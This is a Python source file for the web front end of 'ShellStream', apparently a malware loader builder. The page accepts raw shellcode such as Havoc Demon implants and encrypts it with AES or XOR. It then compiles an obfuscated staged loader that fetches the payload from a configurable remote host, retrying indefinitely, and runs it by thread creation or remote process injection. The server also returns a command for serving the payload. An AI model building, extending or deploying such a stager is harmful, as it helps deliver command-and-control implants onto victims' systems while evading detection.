"""Local web UI for building ShellStream loaders."""

from __future__ import annotations

import base64
import binascii
import json
import re
import secrets
import shlex
import sys
import traceback
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any, Optional
from urllib.parse import unquote, urlsplit

from .builder import BuildError, build_loader
from .compiler import CompilerError
from .model import (
    BuildConfig,
    ConfigError,
    DEFAULT_TARGET_PROCESS,
    DEFAULT_USER_AGENT,
    parse_hex_key,
)

MAX_REQUEST_BYTES = 96 * 1024 * 1024
_BUILD_ID_RE = re.compile(r"^[0-9a-f]{12}$")
_DOWNLOAD_FILES = {"loader.exe", "payload.bin", "build.json"}

INDEX_HTML = r"""<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>ShellStream Builder</title>
<style>
  :root {
    --bg: #0b1016;
    --panel: #131c26;
    --panel-2: #0e161f;
    --border: #243244;
    --text: #dbe7f3;
    --muted: #8194a8;
    --accent: #5eead4;
    --accent-2: #38bdf8;
    --danger: #f87171;
    --ok: #4ade80;
  }
  * { box-sizing: border-box; }
  body {
    margin: 0;
    background: radial-gradient(1200px 600px at 20% -10%, #17283a 0%, var(--bg) 55%);
    color: var(--text);
    font: 14px/1.5 ui-sans-serif, system-ui, -apple-system, "Segoe UI", Roboto, sans-serif;
    min-height: 100vh;
  }
  header {
    padding: 32px 24px 12px;
    max-width: 1100px;
    margin: 0 auto;
  }
  .brand {
    font-size: 28px;
    font-weight: 700;
    letter-spacing: -0.02em;
    display: flex;
    align-items: center;
    gap: 10px;
  }
  .brand .dot {
    width: 12px;
    height: 12px;
    border-radius: 50%;
    background: var(--accent);
    box-shadow: 0 0 18px var(--accent);
  }
  .brand .ver {
    font-size: 12px;
    font-weight: 600;
    color: var(--accent);
    border: 1px solid #1f4b47;
    background: #102a29;
    border-radius: 999px;
    padding: 2px 9px;
    margin-left: 4px;
  }
  .sub { color: var(--muted); margin-top: 6px; }
  main {
    max-width: 1100px;
    margin: 0 auto;
    padding: 12px 24px 64px;
  }
  form { display: grid; gap: 16px; }
  .grid {
    display: grid;
    grid-template-columns: repeat(auto-fit, minmax(310px, 1fr));
    gap: 16px;
  }
  .card {
    background: linear-gradient(180deg, rgba(255,255,255,0.02), transparent), var(--panel);
    border: 1px solid var(--border);
    border-radius: 14px;
    padding: 18px;
    box-shadow: 0 12px 36px rgba(0,0,0,0.22);
  }
  h2 {
    font-size: 13px;
    text-transform: uppercase;
    letter-spacing: 0.09em;
    color: var(--accent);
    margin: 0 0 14px;
    font-weight: 600;
  }
  h3 { font-size: 13px; color: var(--muted); margin: 20px 0 8px; }
  label {
    display: grid;
    gap: 5px;
    color: var(--muted);
    font-size: 12px;
    margin-bottom: 11px;
  }
  label.check {
    display: flex;
    align-items: center;
    gap: 8px;
    color: var(--text);
    margin: 4px 0 12px;
  }
  label.check input { width: auto; accent-color: var(--accent); }
  input, select {
    width: 100%;
    background: var(--panel-2);
    border: 1px solid var(--border);
    color: var(--text);
    border-radius: 8px;
    padding: 9px 10px;
    font: inherit;
    outline: none;
    transition: border-color 0.15s, box-shadow 0.15s;
  }
  input:focus, select:focus {
    border-color: var(--accent);
    box-shadow: 0 0 0 3px rgba(94,234,212,0.12);
  }
  input:disabled { opacity: 0.45; cursor: not-allowed; }
  .row { display: grid; grid-template-columns: 1fr 1fr; gap: 10px; }
  .w-sm { max-width: 130px; }
  .hint { color: var(--muted); font-size: 12px; margin-top: -4px; }
  .file-drop {
    position: relative;
    display: flex;
    align-items: center;
    justify-content: center;
    min-height: 78px;
    border: 1px dashed #35506a;
    border-radius: 10px;
    background: rgba(56,189,248,0.04);
    cursor: pointer;
    text-align: center;
    color: var(--muted);
    transition: border-color 0.15s, background 0.15s;
    padding: 14px;
  }
  .file-drop:hover, .file-drop.drag {
    border-color: var(--accent);
    background: rgba(94,234,212,0.07);
    color: var(--text);
  }
  .file-drop input {
    position: absolute;
    inset: 0;
    opacity: 0;
    cursor: pointer;
  }
  .actions {
    display: flex;
    align-items: center;
    gap: 16px;
    flex-wrap: wrap;
  }
  button {
    background: linear-gradient(135deg, var(--accent), var(--accent-2));
    color: #04131a;
    border: 0;
    border-radius: 9px;
    padding: 11px 20px;
    font: inherit;
    font-weight: 700;
    cursor: pointer;
    box-shadow: 0 8px 24px rgba(56,189,248,0.22);
  }
  button:hover { filter: brightness(1.06); }
  button:disabled { opacity: 0.55; cursor: wait; box-shadow: none; }
  .status { color: var(--muted); }
  .status.ok { color: var(--ok); }
  .status.error { color: var(--danger); }
  .hidden { display: none; }
  .files { display: grid; gap: 8px; }
  .download {
    display: flex;
    justify-content: space-between;
    align-items: center;
    padding: 11px 13px;
    border-radius: 9px;
    border: 1px solid var(--border);
    background: var(--panel-2);
    color: var(--text);
    text-decoration: none;
    font-weight: 600;
  }
  .download:hover { border-color: var(--accent); }
  .download small { color: var(--muted); font-weight: 400; }
  .meta { margin-top: 14px; display: grid; gap: 6px; color: var(--muted); font-size: 13px; }
  .meta b { color: var(--text); font-weight: 600; }
  .serve code {
    display: block;
    margin-top: 5px;
    padding: 10px;
    background: #081017;
    border: 1px solid var(--border);
    border-radius: 8px;
    color: var(--accent);
    overflow-x: auto;
    white-space: pre-wrap;
    word-break: break-all;
    font: 12px/1.5 ui-monospace, SFMono-Regular, Menlo, Consolas, monospace;
  }
  pre#log {
    background: #070d13;
    border: 1px solid var(--border);
    border-radius: 9px;
    padding: 12px;
    color: #b9cadb;
    max-height: 300px;
    overflow: auto;
    white-space: pre-wrap;
    word-break: break-word;
    font: 12px/1.5 ui-monospace, SFMono-Regular, Menlo, Consolas, monospace;
    margin: 0;
  }
  @media (max-width: 560px) {
    .row { grid-template-columns: 1fr; }
    .w-sm { max-width: none; }
  }
</style>
</head>
<body>
<header>
  <div class="brand"><span class="dot"></span>ShellStream <span class="ver">builder v2</span></div>
  <div class="sub">Encrypt shellcode, generate an obfuscated config and compile the staged loader.</div>
</header>
<main>
  <form id="build-form">
    <section class="card">
      <h2>Payload</h2>
      <label class="file-drop" id="drop-zone">
        <input type="file" id="shellcode" required>
        <span id="file-label">Drop raw shellcode (.bin) or click to choose</span>
      </label>
      <div class="hint">Raw position-independent shellcode, e.g. Havoc Demon x64 shellcode.</div>
    </section>

    <div class="grid">
      <section class="card">
        <h2>Transport</h2>
        <div class="row">
          <label>Host
            <input name="host" value="127.0.0.1" required spellcheck="false">
          </label>
          <label class="w-sm">Port
            <input name="port" type="number" min="1" max="65535" value="8080" required>
          </label>
        </div>
        <label>Path
          <input name="path" value="/payload.bin" required spellcheck="false">
        </label>
        <label>User-Agent
          <input name="user_agent" value="__USER_AGENT__" spellcheck="false">
        </label>
        <label class="check"><input type="checkbox" name="https"> Use HTTPS</label>
        <div class="row">
          <label>Custom header name
            <input name="header_name" placeholder="X-Token (optional)" spellcheck="false">
          </label>
          <label>Header value
            <input name="header_value" placeholder="optional" spellcheck="false">
          </label>
        </div>
      </section>

      <section class="card">
        <h2>Encryption</h2>
        <label>Algorithm
          <select name="encryption" id="encryption">
            <option value="aes" selected>AES-256-CBC (recommended)</option>
            <option value="xor">XOR (repeating key)</option>
            <option value="none">None</option>
          </select>
        </label>
        <label>Key (hex, optional)
          <input name="key" id="key" placeholder="auto-generated if empty" spellcheck="false">
        </label>
        <div class="hint" id="key-hint">AES-256 key: 64 hex characters. Leave empty to generate a random key.</div>
      </section>

      <section class="card">
        <h2>Execution</h2>
        <label>Method
          <select name="method" id="method">
            <option value="thread" selected>Thread (CreateThread)</option>
            <option value="self">Self (direct call)</option>
            <option value="spawn">Spawn (remote process injection)</option>
          </select>
        </label>
        <label id="target-label">Target process
          <input name="target_process" id="target_process" value="__TARGET_PROCESS__" spellcheck="false">
        </label>
        <div class="row">
          <label>Retry delay (s)
            <input name="retry_delay" type="number" min="0.1" step="0.1" value="5">
          </label>
          <label>Max attempts
            <input name="max_attempts" type="number" min="0" value="0">
          </label>
        </div>
        <div class="hint">Max attempts 0 = retry forever until the payload is fetched.</div>
      </section>
    </div>

    <section class="card actions">
      <button type="submit" id="build-btn">Encrypt &amp; Build Loader</button>
      <span id="status" class="status"></span>
    </section>
  </form>

  <section class="card result hidden" id="result" style="margin-top:16px">
    <h2>Build Output</h2>
    <div id="result-body"></div>
    <h3>Build Log</h3>
    <pre id="log"></pre>
  </section>
</main>
<script>
const form = document.getElementById('build-form');
const fileInput = document.getElementById('shellcode');
const fileLabel = document.getElementById('file-label');
const dropZone = document.getElementById('drop-zone');
const statusEl = document.getElementById('status');
const resultEl = document.getElementById('result');
const resultBody = document.getElementById('result-body');
const logEl = document.getElementById('log');
const methodSel = document.getElementById('method');
const targetInput = document.getElementById('target_process');
const targetLabel = document.getElementById('target-label');
const encSel = document.getElementById('encryption');
const keyInput = document.getElementById('key');
const keyHint = document.getElementById('key-hint');
const buildBtn = document.getElementById('build-btn');

function syncMethod() {
  const spawn = methodSel.value === 'spawn';
  targetInput.disabled = !spawn;
  targetLabel.style.opacity = spawn ? '1' : '0.45';
}
methodSel.addEventListener('change', syncMethod);
syncMethod();

function syncEncryption() {
  const enc = encSel.value;
  keyInput.disabled = enc === 'none';
  if (enc === 'aes') {
    keyHint.textContent = 'AES-256 key: 64 hex characters. Leave empty to generate a random key.';
  } else if (enc === 'xor') {
    keyHint.textContent = 'XOR key: 1-256 bytes in hex. Leave empty to generate a random key.';
  } else {
    keyHint.textContent = 'Payload is served unencrypted (not recommended).';
  }
}
encSel.addEventListener('change', syncEncryption);
syncEncryption();

function setFile(file) {
  if (!file) return;
  fileLabel.textContent = file.name + ' (' + file.size.toLocaleString() + ' bytes)';
}
fileInput.addEventListener('change', () => setFile(fileInput.files[0]));
['dragenter', 'dragover'].forEach((ev) => dropZone.addEventListener(ev, (e) => {
  e.preventDefault();
  dropZone.classList.add('drag');
}));
['dragleave', 'drop'].forEach((ev) => dropZone.addEventListener(ev, (e) => {
  e.preventDefault();
  dropZone.classList.remove('drag');
}));
dropZone.addEventListener('drop', (e) => {
  const file = e.dataTransfer.files[0];
  if (!file) return;
  const dt = new DataTransfer();
  dt.items.add(file);
  fileInput.files = dt.files;
  setFile(file);
});

function readFileBase64(file) {
  return new Promise((resolve, reject) => {
    const reader = new FileReader();
    reader.onload = () => {
      const result = String(reader.result);
      resolve(result.slice(result.indexOf(',') + 1));
    };
    reader.onerror = () => reject(reader.error || new Error('failed to read file'));
    reader.readAsDataURL(file);
  });
}

function escapeHtml(value) {
  return String(value).replace(/[&<>"']/g, (ch) => ({
    '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;'
  }[ch]));
}

form.addEventListener('submit', async (event) => {
  event.preventDefault();
  const file = fileInput.files[0];
  if (!file) {
    statusEl.textContent = 'Choose a shellcode file first.';
    statusEl.className = 'status error';
    return;
  }
  buildBtn.disabled = true;
  statusEl.textContent = 'Building...';
  statusEl.className = 'status';
  resultEl.classList.add('hidden');
  resultBody.innerHTML = '';
  logEl.textContent = '';
  try {
    const shellcodeB64 = await readFileBase64(file);
    const payload = {
      shellcode_b64: shellcodeB64,
      host: form.elements.host.value,
      port: form.elements.port.value,
      path: form.elements.path.value,
      https: form.elements.https.checked,
      user_agent: form.elements.user_agent.value,
      header_name: form.elements.header_name.value,
      header_value: form.elements.header_value.value,
      encryption: form.elements.encryption.value,
      key: form.elements.key.value,
      method: form.elements.method.value,
      target_process: form.elements.target_process.value,
      retry_delay: form.elements.retry_delay.value,
      max_attempts: form.elements.max_attempts.value,
    };
    const response = await fetch('/api/build', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload),
    });
    const data = await response.json();
    logEl.textContent = (data.logs || []).join('\n');
    if (!data.ok) throw new Error(data.error || 'build failed');
    statusEl.textContent = 'Build complete';
    statusEl.className = 'status ok';
    const filesHtml = (data.files || []).map((f) =>
      '<a class="download" href="' + encodeURI(f.url) + '"><span>' + escapeHtml(f.name) +
      '</span><small>' + Number(f.size).toLocaleString() + ' bytes</small></a>'
    ).join('');
    const cfg = data.manifest ? data.manifest.config : {};
    const target = (cfg.https ? 'https://' : 'http://') + cfg.host + ':' + cfg.port + cfg.path;
    resultBody.innerHTML =
      '<div class="files">' + filesHtml + '</div>' +
      '<div class="meta">' +
      '<div><b>Target:</b> ' + escapeHtml(target) + '</div>' +
      '<div><b>Encryption:</b> ' + escapeHtml(cfg.encryption) + ' &middot; <b>Method:</b> ' + escapeHtml(cfg.method) + '</div>' +
      (data.serve_command ? '<div class="serve"><b>Serve payload:</b><code>' + escapeHtml(data.serve_command) + '</code></div>' : '') +
      '</div>';
    resultEl.classList.remove('hidden');
  } catch (err) {
    statusEl.textContent = (err && err.message) ? err.message : 'Build failed';
    statusEl.className = 'status error';
    resultEl.classList.remove('hidden');
  } finally {
    buildBtn.disabled = false;
  }
});
</script>
</body>
</html>
"""


def _render_index() -> str:
    return (
        INDEX_HTML.replace("__USER_AGENT__", DEFAULT_USER_AGENT)
        .replace("__TARGET_PROCESS__", DEFAULT_TARGET_PROCESS)
    )


def _to_int(data: dict[str, Any], key: str, default: Any) -> int:
    value = data.get(key, default)
    if isinstance(value, bool):
        raise ConfigError(f"{key} must be an integer")
    try:
        return int(value)
    except (TypeError, ValueError) as exc:
        raise ConfigError(f"{key} must be an integer") from exc


def _to_bool(value: Any) -> bool:
    if isinstance(value, bool):
        return value
    if isinstance(value, str):
        return value.strip().lower() in ("1", "true", "yes", "on")
    return bool(value)


def _to_str(data: dict[str, Any], key: str, default: str = "") -> str:
    value = data.get(key, default)
    if value is None:
        return ""
    if not isinstance(value, str):
        raise ConfigError(f"{key} must be a string")
    return value


def _config_from_request(data: dict[str, Any]) -> BuildConfig:
    retry_raw = data.get("retry_delay", 5)
    if isinstance(retry_raw, bool):
        raise ConfigError("retry_delay must be a number")
    try:
        retry_seconds = float(retry_raw)
    except (TypeError, ValueError) as exc:
        raise ConfigError("retry_delay must be a number") from exc
    if retry_seconds != retry_seconds or retry_seconds in (
        float("inf"),
        float("-inf"),
    ):
        raise ConfigError("retry_delay must be finite")
    retry_delay_ms = int(round(retry_seconds * 1000))

    key_text = _to_str(data, "key", "").strip()
    key = parse_hex_key(key_text) if key_text else None

    return BuildConfig(
        host=_to_str(data, "host", "127.0.0.1").strip(),
        port=_to_int(data, "port", 8080),
        path=_to_str(data, "path", "/payload.bin").strip(),
        https=_to_bool(data.get("https", False)),
        user_agent=_to_str(data, "user_agent", DEFAULT_USER_AGENT).strip(),
        header_name=_to_str(data, "header_name", "").strip(),
        header_value=_to_str(data, "header_value", "").strip(),
        encryption=_to_str(data, "encryption", "aes").strip().lower(),
        key=key if key else None,
        method=_to_str(data, "method", "thread").strip().lower(),
        target_process=_to_str(
            data, "target_process", DEFAULT_TARGET_PROCESS
        ).strip(),
        retry_delay_ms=retry_delay_ms,
        max_attempts=_to_int(data, "max_attempts", 0),
        debug=_to_bool(data.get("debug", False)),
    )


class BuilderHTTPServer(ThreadingHTTPServer):
    daemon_threads = True
    allow_reuse_address = True

    def __init__(
        self,
        server_address: tuple[str, int],
        handler: type[BaseHTTPRequestHandler],
        builds_dir: Path,
    ) -> None:
        super().__init__(server_address, handler)
        self.builds_dir = builds_dir


class BuilderHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    server_version = "ShellStreamBuilder"
    sys_version = ""

    def log_message(self, format: str, *args) -> None:  # noqa: A002
        return

    def _send(
        self,
        status: int,
        body: bytes,
        content_type: str,
        extra_headers: Optional[dict[str, str]] = None,
    ) -> None:
        self.send_response(status)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.send_header("X-Content-Type-Options", "nosniff")
        for name, value in (extra_headers or {}).items():
            self.send_header(name, value)
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(body)

    def _send_json(self, status: int, payload: dict[str, Any]) -> None:
        self._send(
            status,
            json.dumps(payload).encode("utf-8"),
            "application/json; charset=utf-8",
        )

    def do_GET(self) -> None:  # noqa: N802
        parsed = urlsplit(self.path)
        if parsed.path in ("/", "/index.html"):
            self._send(
                200,
                _render_index().encode("utf-8"),
                "text/html; charset=utf-8",
            )
            return

        if parsed.path.startswith("/download/"):
            parts = parsed.path.split("/")
            if len(parts) == 4:
                build_id = parts[2]
                filename = unquote(parts[3])
                server = self.server
                assert isinstance(server, BuilderHTTPServer)
                if _BUILD_ID_RE.fullmatch(build_id) and filename in _DOWNLOAD_FILES:
                    path = server.builds_dir / build_id / filename
                    if path.is_file():
                        data = path.read_bytes()
                        content_type = (
                            "application/json"
                            if filename.endswith(".json")
                            else "application/octet-stream"
                        )
                        self._send(
                            200,
                            data,
                            content_type,
                            {
                                "Content-Disposition": (
                                    f'attachment; filename="{filename}"'
                                )
                            },
                        )
                        return
            self._send_json(404, {"ok": False, "error": "not found"})
            return

        self._send_json(404, {"ok": False, "error": "not found"})

    def do_HEAD(self) -> None:  # noqa: N802
        self.do_GET()

    def do_POST(self) -> None:  # noqa: N802
        parsed = urlsplit(self.path)
        if parsed.path != "/api/build":
            self._send_json(404, {"ok": False, "error": "not found"})
            return

        server = self.server
        assert isinstance(server, BuilderHTTPServer)

        try:
            length = int(self.headers.get("Content-Length", "0"))
        except ValueError:
            length = -1
        if length <= 0:
            self._send_json(400, {"ok": False, "error": "invalid request size"})
            return
        if length > MAX_REQUEST_BYTES:
            self._send_json(413, {"ok": False, "error": "request is too large"})
            return

        raw = self.rfile.read(length)
        logs: list[str] = []
        try:
            try:
                data = json.loads(raw.decode("utf-8"))
            except (UnicodeDecodeError, json.JSONDecodeError) as exc:
                raise ConfigError(f"invalid JSON: {exc}") from exc
            if not isinstance(data, dict):
                raise ConfigError("request body must be a JSON object")

            shellcode_b64 = data.get("shellcode_b64", "")
            if not isinstance(shellcode_b64, str) or not shellcode_b64:
                raise ConfigError("shellcode_b64 is required")
            try:
                shellcode = base64.b64decode(shellcode_b64, validate=True)
            except (binascii.Error, ValueError) as exc:
                raise ConfigError(f"invalid shellcode base64: {exc}") from exc

            config = _config_from_request(data)
            build_id = secrets.token_hex(6)
            output_dir = server.builds_dir / build_id
            print(
                f"[*] Web build {build_id}: {len(shellcode)} bytes -> "
                f"{config.host}:{config.port}{config.path} "
                f"({config.encryption}/{config.method})",
                flush=True,
            )
            result = build_loader(
                shellcode,
                config,
                output_dir,
                compiler_preference=_to_str(data, "compiler", "auto") or "auto",
                log_callback=logs.append,
            )
            files = [
                {
                    "name": name,
                    "size": path.stat().st_size,
                    "url": f"/download/{build_id}/{name}",
                }
                for name, path in result.files.items()
            ]
            serve_parts = [
                "python3",
                "server/serve.py",
                "--payload",
                str(output_dir / "payload.bin"),
                "--port",
                str(config.port),
                "--path",
                config.path,
            ]
            if config.header_name:
                serve_parts.extend(
                    ["--header", f"{config.header_name}: {config.header_value}"]
                )
            serve_command = " ".join(
                shlex.quote(part) for part in serve_parts
            )
            response = {
                "ok": True,
                "id": build_id,
                "files": files,
                "logs": result.logs,
                "manifest": result.manifest,
                "serve_command": serve_command,
            }
            self._send_json(200, response)
            print(
                f"[+] Web build {build_id} complete ({len(files)} files)",
                flush=True,
            )
        except (ConfigError, BuildError, CompilerError, ValueError) as exc:
            logs.append(f"[!] {exc}")
            self._send_json(400, {"ok": False, "error": str(exc), "logs": logs})
            print(f"[!] Web build failed: {exc}", file=sys.stderr, flush=True)
        except Exception as exc:  # pragma: no cover - defensive server guard
            logs.append(f"[!] internal error: {exc}")
            self._send_json(
                500,
                {"ok": False, "error": f"internal error: {exc}", "logs": logs},
            )
            print(traceback.format_exc(), file=sys.stderr, flush=True)


def run_webui(
    host: str = "127.0.0.1",
    port: int = 5000,
    builds_dir: str | Path = "shellstream-web-builds",
) -> None:
    builds_path = Path(builds_dir).expanduser().resolve()
    builds_path.mkdir(parents=True, exist_ok=True)
    try:
        server = BuilderHTTPServer((host, port), BuilderHandler, builds_path)
    except OSError as exc:
        raise SystemExit(f"error: cannot bind {host}:{port}: {exc}") from exc

    actual_port = server.server_address[1]
    display_host = "127.0.0.1" if host in ("0.0.0.0", "::") else host
    print(
        f"[*] ShellStream web builder: http://{display_host}:{actual_port}",
        flush=True,
    )
    print(f"[*] Builds directory: {builds_path}", flush=True)
    print("[*] Press Ctrl+C to stop", flush=True)
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[*] Stopping web builder", flush=True)
    finally:
        server.server_close()
